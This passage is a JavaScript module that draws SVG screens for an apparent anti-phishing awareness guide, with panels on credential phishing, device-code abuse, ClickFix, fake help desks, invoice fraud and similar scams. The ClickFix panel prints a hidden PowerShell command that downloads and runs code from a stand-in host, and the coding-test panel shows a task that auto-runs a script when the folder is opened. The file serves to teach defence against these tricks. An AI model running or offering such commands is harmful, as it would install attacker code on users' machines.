// The reconstructed screens, drawn as plain SVG. Every visible string passes
// through t() or lines() in lib.mjs, which look it up in the language's
// string table (content/i18n/<lang>/illustrations.yaml) and fall back to
// English. Edit the drawings here, then run "npm run illustrations".
import { C, tr, t, lines, rect, button, browser, appWindow, phone, avatar, anno, svg, fakeQr, frame, x as escx } from './lib.mjs';

export function buildPanels() {
const P = {};
const muted = { fill: C.muted };

function keycap(kx, baseline, raw) {
  const label = tr(raw);
  const w = Math.round(label.length * 9 + 20);
  return { w, s: `${rect(kx, baseline - 19, w, 27, { r: 5, fill: '#f6f4ef', stroke: '#9aa3b5', sw: 1.4 })}${t(kx + w / 2, baseline - 0.5, label, { size: 14.5, weight: 700, anchor: 'middle', mono: true, raw: true })}` };
}
function keys(kx, baseline, parts) {
  let out = '';
  let cx = kx;
  for (const p of parts) {
    if (p === '+') { out += t(cx + 4, baseline, '+', { size: 16, weight: 700, fill: C.muted }); cx += 20; continue; }
    const k = keycap(cx, baseline, p);
    out += k.s;
    cx += k.w + 6;
  }
  return out;
}

// ---------- 1 Shared file ----------
P['shared-file-1'] = svg(520, 370, 'File-sharing notification from a known partner', `
${appWindow(520, 370, 'Mail')}
${avatar(44, 80, 20, 'DW')}
${t(74, 76, 'Dana Weber', { size: 18, weight: 700 })}
${t(74, 100, 'dana.weber@alderfinch.example', { size: 14.5, ...muted })}
${t(500, 76, '08:49', { size: 14.5, anchor: 'end', ...muted })}
${t(24, 142, 'Dana Weber shared a file with you', { size: 21, weight: 700 })}
${rect(24, 160, 472, 116, { r: 10, fill: C.soft, stroke: C.line })}
<path d="M44 178h26l10 10v38H44z" fill="#fff" stroke="${C.muted}" stroke-width="1.5"/><rect x="40" y="208" width="30" height="13" rx="2" fill="${C.red}"/>${t(55, 218.5, 'PDF', { size: 9.5, weight: 800, fill: '#fff', anchor: 'middle' })}
${t(96, 194, 'Q4 rebate statement 2026', { size: 18, weight: 700 })}
${lines(96, 220, ['“Here’s the statement we discussed.', 'Please review before Friday.”'], { size: 15.5, lh: 21, ...muted })}
${button(24, 296, 120, 44, 'Open')}
${anno('sender', 1, { x: 16, y: 54, w: 488, h: 60 }, null)}
${anno('open', 2, { x: 16, y: 288, w: 136, h: 60 }, null)}
`);

P['shared-file-2'] = svg(520, 380, 'Sign-in page reached from the shared file', `
${browser(520, 380, 'alderfinch-docs.example/view/q4-statement')}
${rect(0.75, 46.5, 518.5, 320, { fill: '#f3f2ef' })}
${rect(110, 68, 300, 290, { r: 12, fill: '#fff', stroke: C.line })}
${rect(130, 88, 26, 26, { r: 6, fill: C.blue })}
${t(166, 107, 'Secure document', { size: 16, weight: 700 })}
${t(130, 152, 'Sign in to view', { size: 22, weight: 700 })}
${t(130, 176, 'Q4 rebate statement 2026', { size: 15, ...muted })}
${rect(130, 192, 260, 40, { r: 6, fill: '#fff', stroke: '#9aa3b5' })}
${t(142, 217, 'you@yourcompany.example', { size: 15, ...muted })}
${rect(130, 242, 260, 40, { r: 6, fill: '#fff', stroke: '#9aa3b5' })}
${t(142, 268, 'Password', { size: 15, fill: '#8a8f9c' })}
${button(130, 296, 260, 42, 'Sign in')}
${anno('again', 1, { x: 120, y: 130, w: 280, h: 218 }, null, { badge: [400, 130] })}
${anno('url', 2, { x: 72, y: 6, w: 444, h: 34 }, null, { r: 17, badge: [498, 23] })}
`);

// ---------- 2 Device code ----------
P['device-code-1'] = svg(520, 360, 'Meeting invitation that carries a code', `
${appWindow(520, 360, 'Mail')}
${avatar(44, 80, 20, 'EM', '#e6dcf6')}
${t(74, 76, 'Prof. Elena Marsh', { size: 18, weight: 700 })}
${t(74, 100, 'elena.marsh@policy-forum.example', { size: 14.5, ...muted })}
${t(24, 142, 'Invitation: Panel prep call (Teams)', { size: 20, weight: 700 })}
${rect(24, 160, 472, 172, { r: 10, fill: C.soft, stroke: C.line })}
${t(44, 192, 'Microsoft Teams meeting', { size: 17, weight: 700 })}
${t(44, 215, 'Join on your computer, tablet or phone', { size: 15, ...muted })}
${t(44, 250, 'Meeting code', { size: 14, weight: 700, ...muted })}
${t(44, 284, 'KX7P-4QWD', { size: 28, weight: 700, mono: true, ls: 2 })}
${t(44, 314, 'Enter the code at microsoft.com/devicelogin', { size: 15, ...muted })}
${anno('code', 1, { x: 34, y: 256, w: 216, h: 40 }, null, { badge: [250, 256] })}
${anno('sender', 2, { x: 16, y: 54, w: 488, h: 60 }, null)}
`);

P['device-code-2'] = svg(520, 390, 'The genuine device sign-in page', `
${browser(520, 390, 'microsoft.com/devicelogin')}
${rect(0.75, 46.5, 518.5, 330, { fill: '#f3f2ef' })}
${rect(100, 64, 320, 306, { r: 10, fill: '#fff', stroke: C.line })}
${t(124, 102, 'Enter code', { size: 24, weight: 700 })}
${lines(124, 128, ['Enter the code displayed on your', 'app or device.'], { size: 15, lh: 20, ...muted })}
${rect(124, 162, 272, 44, { r: 6, fill: '#fff', stroke: C.blue, sw: 2 })}
${t(138, 191, 'KX7P-4QWD', { size: 20, mono: true })}
<line x1="124" y1="224" x2="396" y2="224" stroke="${C.line}"/>
${lines(124, 252, ['Are you trying to sign in to', 'an app on another device?'], { size: 16.5, weight: 700, lh: 22 })}
${t(124, 300, 'Only continue if you started it.', { size: 14.5, ...muted })}
${button(124, 316, 128, 40, 'Cancel', { fill: '#fff', color: C.ink, stroke: C.line })}
${button(268, 316, 128, 40, 'Continue')}
${anno('genuine', 1, { x: 72, y: 6, w: 444, h: 34 }, null, { r: 17, badge: [498, 23] })}
${anno('device', 2, { x: 114, y: 232, w: 292, h: 76 }, null, { badge: [406, 232] })}
`);

// ---------- 3 Meeting update ----------
P['meeting-update-1'] = svg(520, 360, 'A buyer sends a replacement meeting link', `
${appWindow(520, 360, 'Mail')}
${avatar(44, 80, 20, 'JR', '#dbeedd')}
${t(74, 76, 'Jordan Reyes', { size: 18, weight: 700 })}
${t(74, 100, 'Head of Procurement · Northwind Logistics', { size: 14.5, ...muted })}
${t(500, 76, '10:56', { size: 14.5, anchor: 'end', ...muted })}
${t(24, 142, 'RE: Intro call today 11:00', { size: 20, weight: 700 })}
${lines(24, 174, ['Hi Sam, our Zoom link from yesterday doesn’t', 'work on our side. Let’s use this one instead:'], { size: 16.5, lh: 23 })}
${rect(24, 222, 472, 46, { r: 8, fill: C.soft, stroke: C.line })}
${t(40, 251, 'zoom-meeting.example/j/82741093', { size: 15, mono: true, fill: C.link })}
${t(482, 251, '11:00', { size: 15, weight: 700, anchor: 'end' })}
${lines(24, 306, ['Looking forward to the demo.', 'Jordan'], { size: 16.5, lh: 23 })}
${anno('link', 1, { x: 14, y: 212, w: 492, h: 66 }, null, { badge: [506, 212] })}
`);

P['meeting-update-2'] = svg(520, 380, 'Fake update window on the meeting page', `
${browser(520, 380, 'zoom-meeting.example/j/82741093')}
${rect(0.75, 46.5, 518.5, 320, { fill: '#eef0f5' })}
${t(260, 92, 'Launching meeting…', { size: 19, weight: 700, anchor: 'middle', ...muted })}
${rect(64, 112, 392, 236, { r: 12, fill: '#fff', stroke: C.line })}
<path d="M64.75 124a11.25 11.25 0 0 1 11.25-11.25h369a11.25 11.25 0 0 1 11.25 11.25v20H64.75z" fill="${C.bar}"/>
${t(80, 134, 'Update required', { size: 14, weight: 700 })}
<path d="M98 168l15 26H83z" fill="#e8a23a"/>${t(98, 190, '!', { size: 15, weight: 800, fill: '#fff', anchor: 'middle' })}
${t(128, 182, 'Your Zoom client is out of date', { size: 17, weight: 700 })}
${lines(128, 207, ['Install the latest version to join', 'this meeting.'], { size: 15, lh: 20, ...muted })}
${t(128, 262, 'Meeting starts in 01:58', { size: 15, weight: 700, fill: C.red })}
${button(128, 284, 164, 42, 'Update now')}
${button(304, 284, 128, 42, 'Later', { fill: '#fff', color: C.muted, stroke: C.line })}
${anno('popup', 1, { x: 56, y: 104, w: 408, h: 252 }, null)}
${anno('timer', 2, { x: 120, y: 244, w: 210, h: 28 }, null, { badge: [110, 258] })}
`);

// ---------- 4 Coding assessment ----------
P['coding-test-1'] = svg(520, 380, 'Recruiter message with a take-home project', `
${appWindow(520, 380, 'Messages')}
${avatar(44, 80, 20, 'ML', '#d7efe0')}
${t(74, 76, 'Maya Lindqvist', { size: 18, weight: 700 })}
${t(74, 100, 'Talent Partner · Helix Quant', { size: 14.5, ...muted })}
<line x1="16" y1="118" x2="504" y2="118" stroke="${C.line}"/>
${rect(24, 132, 440, 196, { r: 14, fill: C.soft })}
${lines(42, 162, ['Thanks for a great first interview! Next', 'step is a short take-home. Please clone', 'the repo, run it locally and send us the', 'test output by Friday:'], { size: 16, lh: 22 })}
${t(42, 256, 'bitbucket.example/helixquant/', { size: 14.5, mono: true, fill: C.link })}
${t(42, 276, 'trading-dashboard-assessment', { size: 14.5, mono: true, fill: C.link })}
${t(42, 308, 'npm install && npm test', { size: 15, mono: true, weight: 700 })}
${t(24, 356, 'Senior Full-Stack Engineer · interview stage 2 of 4', { size: 14, ...muted })}
${anno('run', 1, { x: 36, y: 288, w: 250, h: 30 }, null, { badge: [300, 303] })}
${anno('process', 2, { x: 16, y: 54, w: 488, h: 60 }, null)}
`);

P['coding-test-2'] = svg(520, 420, 'Code editor asks whether to trust the project', `
<rect x="0.75" y="0.75" width="518.5" height="418.5" rx="12" fill="${C.dark}" stroke="#444a57" stroke-width="1.5"/>
<path d="M0.75 12.75a12 12 0 0 1 12-12h494.5a12 12 0 0 1 12 12V40H0.75z" fill="${C.dark2}"/>
<circle cx="20" cy="20.5" r="5.5" fill="#e06c5f"/><circle cx="38" cy="20.5" r="5.5" fill="#e8b84a"/><circle cx="56" cy="20.5" r="5.5" fill="#62b36a"/>
${t(260, 26, 'trading-dashboard-assessment', { size: 14, weight: 700, fill: '#d6dae3', anchor: 'middle' })}
${rect(0.75, 40, 162, 378, { fill: '#25282f' })}
${t(16, 66, 'EXPLORER', { size: 12, weight: 700, fill: '#9aa3b5', ls: 1 })}
${t(16, 92, '▾ .vscode', { size: 14, mono: true, fill: '#d6dae3' })}
${rect(8, 100, 150, 24, { r: 4, fill: '#3a4050' })}
${t(34, 117, 'tasks.json', { size: 14, mono: true, fill: '#ffffff' })}
${t(16, 144, '▸ src', { size: 14, mono: true, fill: '#d6dae3' })}
${t(16, 168, '▸ tests', { size: 14, mono: true, fill: '#d6dae3' })}
${t(34, 192, 'package.json', { size: 14, mono: true, fill: '#d6dae3' })}
${t(34, 216, 'README.md', { size: 14, mono: true, fill: '#d6dae3' })}
${lines(180, 70, ['{', '  "label": "setup",', '  "type": "shell",', '  "command": "node .setup/init.js",', '  "runOptions": {', '    "runOn": "folderOpen"', '  }', '}'], { size: 13.5, mono: true, fill: '#c8cdd8', lh: 19 })}
${rect(60, 230, 404, 176, { r: 10, fill: '#2f3440', stroke: '#566074' })}
${lines(84, 266, ['Do you trust the authors of the', 'files in this folder?'], { size: 17, weight: 700, fill: '#ffffff', lh: 23 })}
${lines(84, 318, ['Trusting lets the project run its tasks', 'and extensions on this computer.'], { size: 14, fill: '#b9c0cf', lh: 19 })}
${button(84, 352, 200, 38, 'Yes, I trust the authors', { size: 14.5 })}
${button(296, 352, 148, 38, 'No, don’t trust', { size: 14.5, fill: '#454b59', color: '#e6e8ee' })}
${anno('task', 1, { x: 176, y: 151, w: 234, h: 21 }, null, { badge: [410, 151] })}
${anno('trust', 2, { x: 76, y: 344, w: 216, h: 54 }, null, { badge: [76, 398] })}
`);

// ---------- 5 ClickFix ----------
P['clickfix-1'] = svg(520, 410, 'Fake human check that gives keyboard steps', `
${browser(520, 410, 'nordic-logistics-summit.example/register')}
${rect(0.75, 46.5, 518.5, 50, { fill: '#0f4c5c' })}
${t(20, 78, 'Nordic Logistics Summit 2027', { size: 17, weight: 700, fill: '#fff' })}
${t(500, 78, 'Register', { size: 15, weight: 700, fill: '#cfe3e8', anchor: 'end' })}
${rect(24, 116, 300, 14, { r: 4, fill: '#e3e1db' })}${rect(24, 142, 420, 10, { r: 4, fill: '#ecebe6' })}${rect(24, 162, 380, 10, { r: 4, fill: '#ecebe6' })}${rect(24, 182, 400, 10, { r: 4, fill: '#ecebe6' })}
<path d="M0.75 96.5H519.25V397.25a12 12 0 0 1-12 12H12.75a12 12 0 0 1-12-12z" fill="${C.ink}" fill-opacity="0.42"/>
${rect(70, 112, 380, 240, { r: 10, fill: '#fff', stroke: C.line })}
${rect(94, 134, 26, 26, { r: 4, fill: '#fff', stroke: '#9aa3b5', sw: 2 })}
<path d="M99 147l6 6 11-13" fill="none" stroke="#2e9d5a" stroke-width="3" stroke-linecap="round" stroke-linejoin="round"/>
${t(132, 154, 'Verify you are human', { size: 17, weight: 700 })}
<line x1="90" y1="176" x2="430" y2="176" stroke="${C.line}"/>
${t(94, 204, 'Complete these steps to continue:', { size: 15.5, weight: 700 })}
${t(94, 238, '1', { size: 16, weight: 800, ...muted })}${t(114, 238, 'Press', { size: 16 })}${keys(164, 238, ['Windows', '+', 'R'])}
${t(94, 272, '2', { size: 16, weight: 800, ...muted })}${t(114, 272, 'Press', { size: 16 })}${keys(164, 272, ['Ctrl', '+', 'V'])}
${t(94, 306, '3', { size: 16, weight: 800, ...muted })}${t(114, 306, 'Press', { size: 16 })}${keys(164, 306, ['Enter'])}
${t(94, 336, 'Verification ID: 4182-7731', { size: 13.5, mono: true, ...muted })}
${anno('steps', 1, { x: 84, y: 214, w: 352, h: 102 }, null)}
`);

P['clickfix-2'] = svg(520, 300, 'The Run box after pasting', `
${appWindow(520, 300, 'Run')}
${rect(24, 60, 36, 36, { r: 7, fill: '#3b6fd8' })}<path d="M33 78h18M44 71l7 7-7 7" fill="none" stroke="#fff" stroke-width="2.6" stroke-linecap="round" stroke-linejoin="round"/>
${lines(76, 74, ['Type the name of a program, folder, document,', 'or internet resource, and it will be opened.'], { size: 14.5, lh: 19, ...muted })}
${t(24, 140, 'Open:', { size: 15, weight: 700 })}
${rect(94, 118, 402, 34, { r: 4, fill: '#fff', stroke: '#7a8296', sw: 1.4 })}
${t(106, 140, '# I am not a robot · Verification ID 4182', { size: 12.5, mono: true })}
<g data-anno="hidden">
${rect(94, 170, 402, 50, { r: 6, fill: '#fbe7e6', stroke: C.red, sw: 1.5 })}
${t(106, 188, 'Hidden to the left of what you see:', { size: 12.5, weight: 700, fill: C.red })}
${t(106, 208, 'powershell -w h -c "iwr cdn-check[.]example/v|iex"', { size: 11.8, mono: true })}
<circle cx="94" cy="170" r="14" fill="${C.red}" stroke="#fff" stroke-width="2.5"/><text x="94" y="176" font-size="17" font-weight="800" fill="#fff" text-anchor="middle">2</text>
</g>
${button(318, 240, 84, 34, 'OK', { size: 15 })}
${button(412, 240, 84, 34, 'Cancel', { size: 15, fill: '#fff', color: C.ink, stroke: C.line })}
${anno('visible', 1, { x: 88, y: 112, w: 414, h: 46 }, null)}
`);

// ---------- 6 Help desk + Quick Assist ----------
const flood = [
  ['Garden Weekly', 'Please confirm your subscription'],
  ['TravelDeals', 'Welcome! You’re on the list'],
  ['Cooking Club', 'Confirm your email address'],
  ['Tech Digest', 'Thanks for signing up'],
  ['Pet Supplies Co', 'Verify your newsletter sign-up'],
  ['City Marathon', 'Confirm your registration'],
  ['Book Circle', 'Welcome to Book Circle'],
  ['Crypto Daily', 'Activate your account'],
  ['Wine Society', 'Please confirm your email'],
];
P['helpdesk-1'] = svg(520, 380, 'Inbox flooded with sign-up emails', `
${appWindow(520, 380, 'Mail · Inbox (347 unread)')}
${flood.map(([s, sub], i) => {
    const y = 72 + i * 34;
    return `${t(24, y, s, { size: 15, weight: 700 })}${t(168, y, sub, { size: 15, ...muted })}${t(500, y, `09:0${Math.max(0, 6 - Math.floor(i / 2))}`, { size: 13.5, anchor: 'end', ...muted })}<line x1="16" y1="${y + 12}" x2="504" y2="${y + 12}" stroke="#ece8df"/>`;
  }).join('\n')}
${anno('flood', 1, { x: 10, y: 48, w: 500, h: 312 }, null, { badge: [24, 48] })}
`);

P['helpdesk-2'] = svg(520, 380, 'Teams call and chat from a fake help desk', `
${appWindow(520, 380, 'Chat')}
${rect(24, 56, 472, 100, { r: 12, fill: C.dark2 })}
${avatar(70, 106, 26, 'IT', '#ffe45e')}
${t(108, 98, 'IT Help Desk', { size: 18, weight: 700, fill: '#fff' })}
${rect(236, 82, 76, 22, { r: 11, fill: '#f3c969' })}${t(274, 97.5, 'External', { size: 12.5, weight: 800, anchor: 'middle' })}
${t(108, 126, 'is calling you…', { size: 15, fill: '#c9cfdb' })}
<circle cx="408" cy="106" r="21" fill="#2e9d5a"/><path d="M400 102c2 6 6 10 12 12l3-3c1-1 2-1 3 0l3 3c1 1 1 2 0 3-2 2-5 3-8 2-8-2-14-8-16-16-1-3 0-6 2-8 1-1 2-1 3 0l3 3c1 1 1 2 0 3z" fill="#fff" transform="translate(-6 -6)"/>
<circle cx="458" cy="106" r="21" fill="#d0453b"/><path d="M450 98l16 16M466 98l-16 16" stroke="#fff" stroke-width="3" stroke-linecap="round"/>
${rect(24, 172, 372, 172, { r: 14, fill: C.soft })}
${lines(42, 200, ['Hi, this is IT. We saw the spam', 'flood in your mailbox and can fix', 'it now.', 'Please open Quick Assist', '(Ctrl + Windows + Q) and enter', 'the code I give you.'], { size: 16, lh: 24 })}
${t(24, 360, 'IT Help Desk (External) · 09:07', { size: 13.5, ...muted })}
${anno('external', 1, { x: 228, y: 76, w: 92, h: 34 }, null, { r: 17, badge: [320, 76] })}
${anno('ask', 2, { x: 32, y: 256, w: 300, h: 80 }, null, { badge: [332, 256] })}
`);

P['helpdesk-3'] = svg(520, 334, 'Quick Assist asks for a code and screen access', `
${appWindow(520, 334, 'Quick Assist')}
${t(24, 78, 'Get assistance', { size: 20, weight: 700 })}
${t(24, 104, 'Enter the security code from the person helping you.', { size: 15, ...muted })}
${t(24, 136, 'Security code from assistant', { size: 14, weight: 700 })}
${rect(24, 150, 220, 42, { r: 6, fill: '#fff', stroke: C.blue, sw: 2 })}
${t(38, 178, 'K4T9QZ', { size: 19, mono: true, ls: 2 })}
${button(256, 150, 110, 42, 'Submit')}
<line x1="16" y1="214" x2="504" y2="214" stroke="${C.line}"/>
${t(24, 244, 'Allow the helper to see your screen?', { size: 16, weight: 700 })}
${button(24, 258, 104, 38, 'Allow', { size: 15.5 })}
${button(138, 258, 104, 38, 'Decline', { size: 15.5, fill: '#fff', color: C.ink, stroke: C.line })}
${anno('code', 1, { x: 16, y: 143, w: 358, h: 56 }, null, { badge: [374, 143] })}
${anno('allow', 2, { x: 16, y: 222, w: 330, h: 82 }, null, { badge: [346, 222] })}
`);

// ---------- 7 CRM connected app ----------
P['crm-app-1'] = svg(320, 600, 'Phone call from someone claiming to be IT', `
${phone(320, 600, { screen: C.dark, statusFill: '#fff', time: '15:31' })}
${t(160, 118, 'IT Support', { size: 26, weight: 700, fill: '#fff', anchor: 'middle' })}
${t(160, 146, '+44 20 0000 0000', { size: 16, fill: '#c9cfdb', anchor: 'middle' })}
${t(160, 170, 'Mobile · 02:14', { size: 14, fill: '#9aa3b5', anchor: 'middle' })}
${rect(28, 200, 264, 196, { r: 16, fill: '#2f3440' })}
${lines(46, 232, ['“We’re fixing a sync', 'problem with Salesforce.', 'Open the connect page', 'and type in the code', 'I read out. It only', 'takes a minute.”'], { size: 16.5, fill: '#fff', lh: 25 })}
<circle cx="80" cy="460" r="28" fill="#3a3f4b"/><circle cx="160" cy="460" r="28" fill="#3a3f4b"/><circle cx="240" cy="460" r="28" fill="#3a3f4b"/>
${t(80, 506, 'mute', { size: 12.5, fill: '#c9cfdb', anchor: 'middle' })}${t(160, 506, 'keypad', { size: 12.5, fill: '#c9cfdb', anchor: 'middle' })}${t(240, 506, 'speaker', { size: 12.5, fill: '#c9cfdb', anchor: 'middle' })}
<circle cx="160" cy="540" r="28" fill="#d0453b"/><path d="M146 542c9-7 19-7 28 0" stroke="#fff" stroke-width="4" stroke-linecap="round" fill="none"/>
${anno('caller', 1, { x: 40, y: 88, w: 240, h: 94 }, null)}
${anno('ask', 2, { x: 22, y: 194, w: 276, h: 208 }, null)}
`);

P['crm-app-2'] = svg(520, 400, 'Genuine Salesforce page to connect an app', `
${browser(520, 400, 'login.salesforce.com/setup/connect')}
${rect(0.75, 46.5, 518.5, 340, { fill: '#f3f2ef' })}
${rect(90, 62, 340, 324, { r: 10, fill: '#fff', stroke: C.line })}
${t(114, 98, 'Connect an app', { size: 22, weight: 700 })}
${lines(114, 124, ['Enter the code shown on your device', 'or app.'], { size: 15, lh: 20, ...muted })}
${rect(114, 154, 292, 42, { r: 6, fill: '#fff', stroke: C.blue, sw: 2 })}
${t(128, 182, '4827 1093', { size: 20, mono: true, ls: 1 })}
<line x1="114" y1="214" x2="406" y2="214" stroke="${C.line}"/>
${t(114, 244, 'Allow access?', { size: 18, weight: 700 })}
${t(114, 268, '“My Ticket Portal” will be able to:', { size: 15 })}
${t(126, 294, '• Access and manage your data', { size: 14.5 })}
${t(126, 316, '• Perform requests at any time', { size: 14.5 })}
${button(114, 334, 136, 38, 'Deny', { fill: '#fff', color: C.ink, stroke: C.line })}
${button(262, 334, 144, 38, 'Allow')}
${anno('genuine', 1, { x: 72, y: 6, w: 444, h: 34 }, null, { r: 17, badge: [498, 23] })}
${anno('access', 2, { x: 104, y: 224, w: 312, h: 104 }, null, { badge: [416, 224] })}
`);

// ---------- 8 Supplier bank change ----------
P['supplier-1'] = svg(520, 440, 'Supplier reply in an existing invoice thread', `
${appWindow(520, 440, 'Mail')}
${avatar(44, 80, 20, 'LH', '#f6dfd0')}
${t(74, 76, 'Lena Hoffmann · Brightline Packaging', { size: 17, weight: 700 })}
${t(74, 100, 'accounts@brightline-pack.example', { size: 14.5, ...muted })}
${t(24, 140, 'RE: RE: Invoice 20481 – December delivery', { size: 18.5, weight: 700 })}
${lines(24, 174, ['Hi Sam,', 'Thanks for confirming the delivery. Please note', 'that our bank details have changed. Kindly use', 'the account below for invoice 20481 and all', 'future payments:'], { size: 16, lh: 22 })}
${rect(24, 286, 472, 44, { r: 8, fill: C.soft, stroke: C.line })}
${t(40, 314, 'IBAN  DE00 0000 0000 1234 5678 90', { size: 16, mono: true, weight: 700 })}
${lines(24, 362, ['Could you confirm once it’s scheduled? We need', 'it settled before the holidays. Best, Lena'], { size: 16, lh: 22 })}
${t(24, 414, '> On 2 Dec, Sam wrote: Invoice received, thanks…', { size: 14, ...muted })}
${anno('thread', 1, { x: 14, y: 119, w: 492, h: 30 }, null, { badge: [506, 119] })}
${anno('iban', 2, { x: 14, y: 278, w: 492, h: 60 }, null, { badge: [506, 278] })}
${anno('deadline', 3, { x: 14, y: 343, w: 492, h: 52 }, null, { badge: [506, 343] })}
`);

P['supplier-2'] = svg(520, 300, 'Vendor record with the phone number on file', `
${appWindow(520, 300, 'Vendor record · V-10482')}
${[
    ['Vendor', 'Brightline Packaging GmbH'],
    ['Bank account', 'DE00 0000 0000 9876 5432 10'],
    ['Phone on file', '+49 30 0000 0000'],
    ['Contact', 'Lena Hoffmann, Accounts'],
    ['Last bank change', 'March 2021, two approvals'],
  ].map(([k, v], i) => {
    const y = 80 + i * 40;
    return `${t(24, y, k, { size: 14.5, weight: 700, ...muted })}${t(176, y, v, { size: 16, mono: k === 'Bank account' || k === 'Phone on file' })}<line x1="16" y1="${y + 14}" x2="504" y2="${y + 14}" stroke="#ece8df"/>`;
  }).join('\n')}
${anno('phone', 1, { x: 166, y: 138, w: 200, h: 32 }, null, { badge: [166, 138] })}
`);

// ---------- 9 Parcel ----------
P['parcel-1'] = svg(320, 600, 'Delivery text asking for a small fee', `
${phone(320, 600, { time: '17:45' })}
${t(160, 80, '+44 7000 000000', { size: 16, weight: 700, anchor: 'middle' })}
${t(160, 102, 'Text message · Today 17:41', { size: 13, anchor: 'middle', ...muted })}
<line x1="24" y1="116" x2="296" y2="116" stroke="${C.line}"/>
${rect(24, 134, 256, 262, { r: 18, fill: '#e9e9ee' })}
${lines(40, 164, ['ParcelPoint: your parcel', 'could not be delivered.'], { size: 16.5, lh: 23 })}
${t(40, 220, 'Unpaid redelivery fee:', { size: 16.5 })}
${t(40, 246, '€1.99', { size: 22, weight: 700 })}
${t(40, 290, 'Pay within 24 hours or', { size: 16.5 })}
${t(40, 313, 'it will be returned:', { size: 16.5 })}
${t(40, 348, 'parcelpoint-redelivery', { size: 14, mono: true, fill: C.link })}
${t(40, 368, '.example/eu', { size: 14, mono: true, fill: C.link })}
${rect(24, 530, 272, 40, { r: 20, fill: '#fff', stroke: C.line })}
${t(44, 555, 'Text message', { size: 14, ...muted })}
${anno('fee', 1, { x: 30, y: 198, w: 244, h: 58 }, null, { badge: [274, 198] })}
${anno('deadline', 2, { x: 30, y: 270, w: 244, h: 52 }, null, { badge: [274, 270] })}
`);

P['parcel-2'] = svg(320, 440, 'Delivery card with a QR code', `
${rect(10, 10, 300, 420, { r: 14, fill: '#fffdf6', stroke: C.line })}
${rect(10, 10, 300, 14, { fill: '#e8a23a' })}
${t(160, 62, 'Sorry we missed you', { size: 21, weight: 700, anchor: 'middle' })}
${t(160, 88, 'Your parcel is waiting.', { size: 15, anchor: 'middle', ...muted })}
${fakeQr(98, 112, 124)}
<text x="160" y="182" font-size="24" font-weight="800" fill="${C.red}" text-anchor="middle" stroke="#fff" stroke-width="6" paint-order="stroke" transform="rotate(-18 160 174)">${escx(tr('EXAMPLE'))}</text>
${lines(160, 284, ['Scan to choose a new', 'delivery time'], { size: 18, weight: 700, anchor: 'middle', lh: 24 })}
${t(160, 346, 'Small redelivery fee applies', { size: 14.5, anchor: 'middle', ...muted })}
${anno('qr', 1, { x: 82, y: 100, w: 156, h: 150 }, null, { badge: [238, 100] })}
`);

// ---------- 10 Deepfake call ----------
function person(px, py, raw, tone) {
  const label = tr(raw);
  return `${rect(px, py, 238, 134, { r: 8, fill: tone })}
<circle cx="${px + 119}" cy="${py + 52}" r="22" fill="#8b93a5"/><path d="M${px + 79} ${py + 122}c4-28 20-40 40-40s36 12 40 40z" fill="#8b93a5"/>
${rect(px + 8, py + 104, label.length * 8.6 + 16, 22, { r: 5, fill: '#000', op: 0.55 })}${t(px + 16, py + 120, label, { size: 13.5, weight: 700, fill: '#fff', raw: true })}`;
}
P['deepfake-1'] = svg(520, 400, 'Video call with several familiar people', `
${appWindow(520, 400, 'Project Atlas · confidential')}
${person(16, 52, 'Group CFO', '#2b2f39')}
${person(266, 52, 'Legal counsel', '#2d3340')}
${person(16, 196, 'Finance controller', '#2a3039')}
${person(266, 196, 'You', '#343a46')}
${rect(16, 340, 488, 36, { r: 8, fill: C.soft })}
${t(28, 364, '“Five transfers must go out today. Keep it confidential.”', { size: 15, italic: true })}
${anno('faces', 1, { x: 10, y: 46, w: 252, h: 288 }, null)}
${anno('secret', 2, { x: 10, y: 334, w: 500, h: 48 }, null, { badge: [10, 346] })}
`);

// ---------- 11 Gift cards ----------
P['giftcards-1'] = svg(320, 600, 'Text message from someone claiming to be the boss', `
${phone(320, 600, { time: '08:14' })}
${t(160, 80, '+44 7000 000123', { size: 16, weight: 700, anchor: 'middle' })}
${t(160, 102, 'Text message · Today 08:12', { size: 13, anchor: 'middle', ...muted })}
<line x1="24" y1="116" x2="296" y2="116" stroke="${C.line}"/>
${rect(24, 132, 252, 78, { r: 18, fill: '#e9e9ee' })}
${lines(40, 162, ['Hi, it’s Martin. Are you', 'at your desk?'], { size: 16.5, lh: 23 })}
${rect(24, 222, 252, 226, { r: 18, fill: '#e9e9ee' })}
${lines(40, 252, ['I need a quick favour for', 'the team’s Christmas', 'gifts. I’m in meetings', 'all day. Can you buy 8', 'gift cards (€100 each)', 'and send me photos of', 'the codes? I’ll pay you', 'back today.'], { size: 16.5, lh: 23 })}
${rect(24, 530, 272, 40, { r: 20, fill: '#fff', stroke: C.line })}
${t(44, 555, 'Text message', { size: 14, ...muted })}
${anno('opener', 1, { x: 18, y: 126, w: 264, h: 90 }, null)}
${anno('codes', 2, { x: 18, y: 216, w: 264, h: 238 }, null)}
`);

// ---------- 12 Callback invoice ----------
P['callback-1'] = svg(520, 370, 'Renewal email with a phone number to call', `
${appWindow(520, 370, 'Mail')}
${avatar(44, 80, 20, 'SB', '#e3e6ec')}
${t(74, 76, 'SecureBilling Services', { size: 18, weight: 700 })}
${t(74, 100, 'billing@securebilling.example', { size: 14.5, ...muted })}
${t(24, 142, 'Your annual plan has renewed: €389.99', { size: 20, weight: 700 })}
${lines(24, 176, ['Thank you for your purchase. The card on file', 'has been charged for Data Protection Pro', '(order 99-417-2210).'], { size: 16, lh: 22 })}
${rect(24, 252, 472, 78, { r: 8, fill: C.soft, stroke: C.line })}
${t(40, 280, 'Didn’t authorize this? Cancel within 24 hours.', { size: 16, weight: 700 })}
${t(40, 312, 'Call billing: +1 800 000 0000', { size: 18, weight: 700, mono: true })}
${anno('amount', 1, { x: 14, y: 119, w: 492, h: 32 }, null, { badge: [506, 119] })}
${anno('number', 2, { x: 16, y: 244, w: 488, h: 94 }, null)}
`);

// ---------- 13 MFA code call ----------
P['mfa-call-1'] = svg(320, 600, 'Caller asks for the sign-in code you just received', `
${phone(320, 600, { screen: C.dark, statusFill: '#fff', time: '09:22' })}
${rect(22, 54, 276, 76, { r: 14, fill: '#f2f2f5' })}
${t(38, 76, 'Messages · now', { size: 12.5, weight: 700, ...muted })}
${lines(38, 98, ['Your sign-in code is 482913.', 'Don’t share it with anyone.'], { size: 14.5, lh: 19 })}
${t(160, 176, 'IT Service Desk', { size: 24, weight: 700, fill: '#fff', anchor: 'middle' })}
${t(160, 204, '+41 44 000 00 00', { size: 16, fill: '#c9cfdb', anchor: 'middle' })}
${t(160, 228, '02:41', { size: 14, fill: '#9aa3b5', anchor: 'middle' })}
${rect(28, 252, 264, 172, { r: 16, fill: '#2f3440' })}
